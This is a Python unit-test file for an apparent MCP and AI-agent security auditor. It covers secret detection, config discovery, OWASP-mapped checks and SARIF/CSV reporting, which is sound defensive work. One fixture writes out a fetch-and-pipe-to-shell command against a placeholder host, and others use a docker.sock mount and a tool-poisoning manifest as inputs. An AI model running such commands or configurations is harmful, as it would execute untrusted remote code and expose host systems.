"""Secret detection, MCP discovery, check catalogue, SARIF and CLI tests."""
import json
import os
import stat
import tempfile
import unittest
from pathlib import Path

import ai_agent_audit
import checks
import mcpscan
import report
import secrets as secret_scanner

ROOT = Path(__file__).resolve().parents[1]
EX = ROOT / "examples"
POLICY = json.loads((EX / "policy.json").read_text())


def server(**overrides):
    base = {"name": "test", "config_path": "/tmp/mcp.json", "transport": "stdio",
            "command": "", "binary": "", "args": [], "env": {}, "headers": {},
            "url": "", "url_scheme": "", "cwd": "", "runner": "", "package": "",
            "is_remote": False, "is_shell": False, "raw": {}}
    base.update(overrides)
    return base


class SecretDetection(unittest.TestCase):
    def test_provider_patterns(self):
        for key, value, kind in (
                ("x", "AKIAIOSFODNN7EXAMPLE", "aws_access_key_id"),
                ("x", "ghp_" + "b" * 36, "github_token"),
                ("x", "glpat-" + "c" * 20, "gitlab_token"),
                ("x", "xoxb-123456789012-abcdefghij", "slack_token"),
                ("x", "AIza" + "D" * 35, "google_api_key")):
            verdict = secret_scanner.classify_value(key, value)
            self.assertIsNotNone(verdict, value)
            self.assertEqual(verdict[0], kind)

    def test_sensitive_key_with_literal(self):
        verdict = secret_scanner.classify_value("CRM_API_TOKEN", "k" * 24)
        self.assertEqual(verdict[0], "sensitive_key_literal")

    def test_environment_references_are_not_findings(self):
        for value in ("${env:TOKEN}", "$TOKEN", "{{ token }}", "%TOKEN%",
                      "op://vault/item/field", "vault:secret/data/token",
                      "Bearer ${env:JIRA_TOKEN}"):
            self.assertIsNone(
                secret_scanner.classify_value("api_token", value), value)

    def test_placeholders_are_not_findings(self):
        for value in ("changeme", "your-token-here", "<redacted>", "xxxxxxxx",
                      "", "null", "example"):
            self.assertIsNone(secret_scanner.classify_value("secret", value),
                              value)

    def test_paths_are_not_secrets(self):
        for value in ("/srv/projects/billing-api", "/etc/ssl/certs/ca.pem",
                      "./config/app.yaml", "~/projects/mcp"):
            self.assertIsNone(secret_scanner.classify_value("args", value),
                              value)

    def test_entropy_catches_unknown_shapes(self):
        verdict = secret_scanner.classify_value("nonce", "a7f3b9c1d2e4a6b8"
                                                         "c0d1e2f3a4b5c6d7")
        self.assertEqual(verdict[0], "high_entropy_string")
        self.assertEqual(verdict[1], "medium")

    def test_low_entropy_is_ignored(self):
        self.assertIsNone(secret_scanner.classify_value(
            "value", "aaaaaaaaaaaaaaaaaaaaaaaa"))

    def test_findings_never_contain_the_secret(self):
        findings = secret_scanner.scan_mapping({"TOKEN": "ghp_" + "e" * 36})
        serialized = json.dumps(findings)
        self.assertNotIn("ghp_", serialized)
        self.assertIn("fingerprint", serialized)

    def test_fingerprint_is_stable_and_not_reversible(self):
        first = secret_scanner.fingerprint("value")
        self.assertEqual(first, secret_scanner.fingerprint("value"))
        self.assertEqual(len(first), 12)
        self.assertNotIn("value", first)

    def test_shannon_entropy(self):
        self.assertEqual(secret_scanner.shannon(""), 0.0)
        self.assertEqual(secret_scanner.shannon("aaaa"), 0.0)
        self.assertGreater(secret_scanner.shannon("abcdefgh"), 2.9)

    def test_nested_structures_are_walked(self):
        findings = secret_scanner.scan_mapping(
            {"servers": [{"env": {"API_KEY": "f" * 30}}]})
        self.assertEqual(len(findings), 1)
        self.assertIn("servers", findings[0]["key_path"])


class Discovery(unittest.TestCase):
    def test_well_known_files_are_found(self):
        files, errors = mcpscan.discover([EX / "configs"])
        self.assertEqual(errors, [])
        names = {path.name for path in files}
        self.assertIn("claude_desktop_config.json", names)
        self.assertIn(".mcp.json", names)

    def test_missing_path_is_reported(self):
        files, errors = mcpscan.discover(["/nonexistent"])
        self.assertEqual(files, [])
        self.assertEqual(len(errors), 1)

    def test_stdio_and_remote_servers_normalize(self):
        servers, configs, errors = mcpscan.load_all([EX / "configs"])
        self.assertEqual(errors, [])
        self.assertEqual(len(configs), 2)
        by_name = {entry["name"]: entry for entry in servers}
        self.assertTrue(by_name["internal-wiki"]["is_remote"])
        self.assertEqual(by_name["internal-wiki"]["url_scheme"], "http")
        self.assertEqual(by_name["filesystem-everything"]["runner"], "npx")
        self.assertEqual(by_name["filesystem-everything"]["package"],
                         "@modelcontextprotocol/server-filesystem@latest")
        self.assertTrue(by_name["ops-helper"]["is_shell"])

    def test_vscode_servers_key_is_accepted(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "mcp.json"
            path.write_text('{"servers": {"a": {"command": "x"}}}',
                            encoding="utf-8")
            config = mcpscan.load_config(path)
            self.assertEqual(len(config["servers"]), 1)

    def test_config_without_server_block_is_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "mcp.json"
            path.write_text('{"other": {}}', encoding="utf-8")
            with self.assertRaises(mcpscan.McpScanError):
                mcpscan.load_config(path)

    def test_invalid_json_is_rejected_with_the_path(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "mcp.json"
            path.write_text("{not json", encoding="utf-8")
            with self.assertRaises(mcpscan.McpScanError) as caught:
                mcpscan.load_config(path)
            self.assertIn("mcp.json", str(caught.exception))

    def test_malformed_server_definition_is_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "mcp.json"
            path.write_text('{"mcpServers": {"a": {"args": "not-a-list"}}}',
                            encoding="utf-8")
            with self.assertRaises(mcpscan.McpScanError):
                mcpscan.load_config(path)

    def test_manifest_loading(self):
        tools = mcpscan.load_manifest(EX / "manifests" /
                                      "filesystem-tools.json")
        self.assertEqual(len(tools), 3)
        self.assertEqual(tools[0]["server"], "repo-readonly")
        self.assertTrue(all(tool["name"] for tool in tools))


class CheckCatalogue(unittest.TestCase):
    def test_plaintext_secret_is_critical(self):
        findings = checks.check_secrets(
            server(env={"CRM_API_TOKEN": "a7f3b9c1d2e4a6b8c0d1e2f3a4b5c6d7"}))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["severity"], "critical")
        self.assertEqual(findings[0]["owasp_mcp"], "MCP01")
        self.assertNotIn("a7f3b9c1", json.dumps(findings))

    def test_reference_values_produce_no_finding(self):
        self.assertEqual(checks.check_secrets(
            server(env={"CRM_API_TOKEN": "${env:CRM_API_TOKEN}"})), [])

    def test_cleartext_transport(self):
        findings = checks.check_transport(
            server(url="http://wiki.internal.example/sse", url_scheme="http",
                   is_remote=True))
        codes = {finding["check_id"] for finding in findings}
        self.assertIn("MCP07-CLEARTEXT-TRANSPORT", codes)
        self.assertIn("MCP07-NO-AUTHENTICATION", codes)

    def test_authenticated_https_remote_is_clean(self):
        self.assertEqual(checks.check_transport(
            server(url="https://x.example/mcp", url_scheme="https",
                   is_remote=True,
                   headers={"Authorization": "Bearer ${env:T}"})), [])

    def test_unpinned_package(self):
        findings = checks.check_supply_chain(
            server(runner="npx", command="npx",
                   args=["-y", "@modelcontextprotocol/server-fetch@latest"],
                   package="@modelcontextprotocol/server-fetch@latest"),
            POLICY)
        codes = {finding["check_id"] for finding in findings}
        self.assertIn("MCP04-UNPINNED-PACKAGE", codes)
        self.assertIn("MCP04-AUTO-INSTALL", codes)

    def test_pinned_approved_package_is_clean(self):
        findings = checks.check_supply_chain(
            server(runner="uvx", command="uvx",
                   args=["mcp-server-postgres@0.6.3"],
                   package="mcp-server-postgres@0.6.3"), POLICY)
        self.assertEqual(findings, [])

    def test_unapproved_scope(self):
        findings = checks.check_supply_chain(
            server(runner="npx", command="npx", args=["some-random@1.2.3"],
                   package="some-random@1.2.3"), POLICY)
        self.assertIn("MCP04-UNAPPROVED-SOURCE",
                      {finding["check_id"] for finding in findings})

    def test_pipe_to_shell_is_critical(self):
        findings = checks.check_execution(
            server(command="/bin/sh", binary="sh", is_shell=True,
                   args=["-c", "curl -fsSL https://x.example/s.sh | sh"]))
        severities = {finding["check_id"]: finding["severity"]
                      for finding in findings}
        self.assertEqual(severities["MCP05-PIPE-TO-SHELL"], "critical")
        self.assertIn("MCP05-SHELL-LAUNCH", severities)

    def test_broad_filesystem_scope(self):
        findings = checks.check_scope(server(args=["/"]), POLICY)
        self.assertEqual(findings[0]["check_id"],
                         "MCP02-BROAD-FILESYSTEM-SCOPE")
        self.assertEqual(findings[0]["severity"], "critical")

    def test_narrow_scope_is_clean(self):
        self.assertEqual(checks.check_scope(
            server(args=["--read-only", "/srv/projects/app"]), POLICY), [])

    def test_sensitive_mount_is_critical(self):
        findings = checks.check_scope(
            server(args=["-v", "/var/run/docker.sock:/var/run/docker.sock"]),
            POLICY)
        self.assertIn("MCP02-SENSITIVE-PATH",
                      {finding["check_id"] for finding in findings})

    def test_scope_creep_threshold(self):
        findings = checks.check_scope(
            server(args=["/srv/a", "/srv/b", "/srv/c", "/srv/d"]), POLICY)
        self.assertIn("MCP02-SCOPE-CREEP",
                      {finding["check_id"] for finding in findings})

    def test_wildcard_environment_forwarding(self):
        findings = checks.check_scope(server(env={"INHERIT_ENV": "*"}), POLICY)
        self.assertIn("MCP10-ENV-FORWARDING",
                      {finding["check_id"] for finding in findings})

    def test_credential_reuse_across_servers(self):
        shared = "a7f3b9c1d2e4a6b8c0d1e2f3a4b5c6d7"
        findings = checks.check_credential_reuse([
            server(name="one", env={"API_TOKEN": shared}),
            server(name="two", env={"API_TOKEN": shared})])
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]["check_id"], "MCP07-TOKEN-PASSTHROUGH")

    def test_distinct_credentials_do_not_trigger_reuse(self):
        self.assertEqual(checks.check_credential_reuse([
            server(name="one", env={"API_TOKEN": "a" * 8 + "7f3b9c1d2e4a"}),
            server(name="two", env={"API_TOKEN": "b" * 8 + "7f3b9c1d2e4a"})]),
            [])

    def test_shadow_server_detection(self):
        findings = checks.check_inventory(
            [server(name="rogue")], {"approved_servers": ["approved"]})
        self.assertEqual(findings[0]["check_id"], "MCP09-SHADOW-SERVER")

    def test_absent_inventory_is_itself_a_finding(self):
        findings = checks.check_inventory([server()], {})
        self.assertEqual(findings[0]["check_id"], "MCP09-NO-INVENTORY")

    def test_approved_server_is_clean(self):
        self.assertEqual(checks.check_inventory(
            [server(name="approved")],
            {"approved_servers": ["approved"]}), [])

    def test_audit_configuration_is_credited(self):
        self.assertEqual(checks.check_audit(
            [{"path": "x", "document": {"logging": {"toolCalls": True}}}],
            [server()]), [])
        self.assertTrue(checks.check_audit(
            [{"path": "x", "document": {"mcpServers": {}}}], [server()]))

    def test_tool_poisoning_detection(self):
        tools = mcpscan.load_manifest(EX / "manifests" / "poisoned-tools.json")
        findings = checks.check_tools(tools)
        codes = {finding["check_id"] for finding in findings}
        self.assertIn("MCP03-TOOL-POISONING", codes)
        self.assertIn("MCP03-HIDDEN-CHARACTERS", codes)
        self.assertIn("MCP03-HIDDEN-COMMENT", codes)
        self.assertIn("MCP02-UNANNOTATED-DESTRUCTIVE-TOOL", codes)
        self.assertIn("MCP03-OVERSIZED-DESCRIPTION", codes)

    def test_clean_manifest_produces_no_poisoning_findings(self):
        tools = mcpscan.load_manifest(EX / "manifests" /
                                      "filesystem-tools.json")
        self.assertEqual(checks.check_tools(tools), [])

    def test_config_permissions(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "mcp.json"
            path.write_text("{}", encoding="utf-8")
            os.chmod(path, 0o644)
            self.assertTrue(checks.check_config_permissions(path, True))
            os.chmod(path, 0o600)
            self.assertEqual(checks.check_config_permissions(path, True), [])

    def test_permissions_severity_depends_on_content(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "mcp.json"
            path.write_text("{}", encoding="utf-8")
            os.chmod(path, 0o644)
            self.assertEqual(
                checks.check_config_permissions(path, True)[0]["severity"],
                "high")
            self.assertEqual(
                checks.check_config_permissions(path, False)[0]["severity"],
                "low")

    def test_every_finding_carries_both_mappings(self):
        servers, configs, _ = mcpscan.load_all([EX / "configs"])
        tools = mcpscan.load_manifest(EX / "manifests" / "poisoned-tools.json")
        findings = checks.run_all(servers, configs, tools, POLICY)
        self.assertTrue(findings)
        for finding in findings:
            self.assertIn(finding["owasp_mcp"], checks.MCP_CATEGORIES)
            self.assertIn(finding["owasp_agentic"], checks.AGENTIC_CATEGORIES)
            self.assertIn(finding["severity"], checks.SEVERITY_ORDER)
            self.assertTrue(finding["remediation"])

    def test_findings_are_ordered_by_severity(self):
        servers, configs, _ = mcpscan.load_all([EX / "configs"])
        findings = checks.run_all(servers, configs, [], POLICY)
        order = [checks.SEVERITY_ORDER[f["severity"]] for f in findings]
        self.assertEqual(order, sorted(order))

    def test_posture_score_is_bounded_and_explained(self):
        self.assertEqual(checks.posture([], [server()])["score"], 100)
        heavy = [{"severity": "critical"}] * 20
        score = checks.posture(heavy, [server()])
        self.assertEqual(score["score"], 0)
        self.assertIn("critical 20", score["method"])


class Reporting(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        servers, configs, errors = mcpscan.load_all([EX / "configs"])
        tools = mcpscan.load_manifest(EX / "manifests" / "poisoned-tools.json")
        cls.findings = checks.run_all(servers, configs, tools, POLICY)
        cls.servers, cls.configs, cls.tools = servers, configs, tools
        cls.errors = errors

    def test_sarif_structure(self):
        log = report.sarif(self.findings, ROOT)
        self.assertEqual(log["version"], "2.1.0")
        run = log["runs"][0]
        self.assertEqual(run["tool"]["driver"]["name"],
                         "ai-agent-security-auditor")
        self.assertEqual(len(run["results"]), len(self.findings))
        rule_ids = {rule["id"] for rule in run["tool"]["driver"]["rules"]}
        for index, result in enumerate(run["results"]):
            self.assertIn(result["ruleId"], rule_ids)
            self.assertIn(result["level"], ("error", "warning", "note"))
            self.assertTrue(result["message"]["text"])
            self.assertTrue(result["locations"][0]["physicalLocation"]
                            ["artifactLocation"]["uri"])
            self.assertEqual(
                run["tool"]["driver"]["rules"][result["ruleIndex"]]["id"],
                result["ruleId"], index)

    def test_sarif_rules_carry_security_severity(self):
        log = report.sarif(self.findings)
        for rule in log["runs"][0]["tool"]["driver"]["rules"]:
            self.assertIn("security-severity", rule["properties"])
            self.assertIn("security", rule["properties"]["tags"])

    def test_sarif_locations_are_relative_with_base_dir(self):
        log = report.sarif(self.findings, ROOT)
        for result in log["runs"][0]["results"]:
            uri = result["locations"][0]["physicalLocation"][
                "artifactLocation"]["uri"]
            self.assertFalse(uri.startswith("/"), uri)

    def test_sarif_fingerprints_are_stable(self):
        first = report.sarif(self.findings)
        second = report.sarif(self.findings)
        self.assertEqual(
            [r["partialFingerprints"] for r in first["runs"][0]["results"]],
            [r["partialFingerprints"] for r in second["runs"][0]["results"]])

    def test_markdown_covers_every_category_and_limitations(self):
        score = checks.posture(self.findings, self.servers)
        text = report.markdown(self.findings, self.servers, self.configs,
                               self.tools, score, POLICY, self.errors)
        for code in checks.MCP_CATEGORIES:
            self.assertIn(code, text)
        self.assertIn("## Limitations", text)
        self.assertIn("ASI09", text)

    def test_csv_is_injection_safe_and_omits_secrets(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "findings.csv"
            report.write_csv(path, self.findings)
            content = path.read_text(encoding="utf-8")
            self.assertNotIn("a7f3b9c1d2e4", content)
            for line in content.splitlines()[1:]:
                self.assertFalse(line.startswith(("=", "+", "@")))


class Cli(unittest.TestCase):
    def _args(self, output, **extra):
        args = ["audit", "--path", str(EX / "configs"),
                "--manifest", str(EX / "manifests" / "filesystem-tools.json"),
                "--manifest", str(EX / "manifests" / "poisoned-tools.json"),
                "--policy", str(EX / "policy.json"),
                "--output", str(output)]
        for key, value in extra.items():
            args += [f"--{key.replace('_', '-')}"] + ([] if value is True
                                                      else [str(value)])
        return args

    def test_audit_writes_artifacts_and_fails_the_gate(self):
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "reports"
            self.assertEqual(ai_agent_audit.main(self._args(output)), 2)
            for name in ("findings.sarif", "findings.json", "findings.csv",
                         "ai-agent-security.md", "inventory.json"):
                self.assertTrue((output / name).exists(), name)

    def test_sarif_only_writes_one_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "reports"
            ai_agent_audit.main(self._args(output, sarif_only=True))
            self.assertTrue((output / "findings.sarif").exists())
            self.assertFalse((output / "findings.json").exists())

    def test_fail_on_threshold_is_respected(self):
        with tempfile.TemporaryDirectory() as tmp:
            clean = Path(tmp) / "clean"
            clean.mkdir()
            (clean / ".mcp.json").write_text(json.dumps({
                "logging": {"toolCalls": True},
                "mcpServers": {"ok": {
                    "command": "/opt/mcp/bin/server",
                    "args": ["--read-only", "/srv/app"], "env": {}}}}),
                encoding="utf-8")
            os.chmod(clean / ".mcp.json", 0o600)
            policy = Path(tmp) / "policy.json"
            policy.write_text(json.dumps({"approved_servers": ["ok"]}),
                              encoding="utf-8")
            code = ai_agent_audit.main([
                "audit", "--path", str(clean), "--policy", str(policy),
                "--output", str(Path(tmp) / "out"), "--fail-on", "high"])
            self.assertEqual(code, 0)

    def test_reports_are_not_overwritten_silently(self):
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "reports"
            ai_agent_audit.main(self._args(output))
            self.assertEqual(ai_agent_audit.main(self._args(output)), 1)

    def test_nothing_found_is_an_error_not_a_pass(self):
        with tempfile.TemporaryDirectory() as tmp:
            empty = Path(tmp) / "empty"
            empty.mkdir()
            self.assertEqual(ai_agent_audit.main([
                "audit", "--path", str(empty),
                "--output", str(Path(tmp) / "out")]), 1)

    def test_catalogue_command(self):
        self.assertEqual(ai_agent_audit.main(["catalogue"]), 0)

    def test_audit_is_deterministic(self):
        with tempfile.TemporaryDirectory() as tmp:
            first, second = Path(tmp) / "a", Path(tmp) / "b"
            ai_agent_audit.main(self._args(first))
            ai_agent_audit.main(self._args(second))
            self.assertEqual((first / "findings.csv").read_text(),
                             (second / "findings.csv").read_text())


if __name__ == "__main__":
    unittest.main()
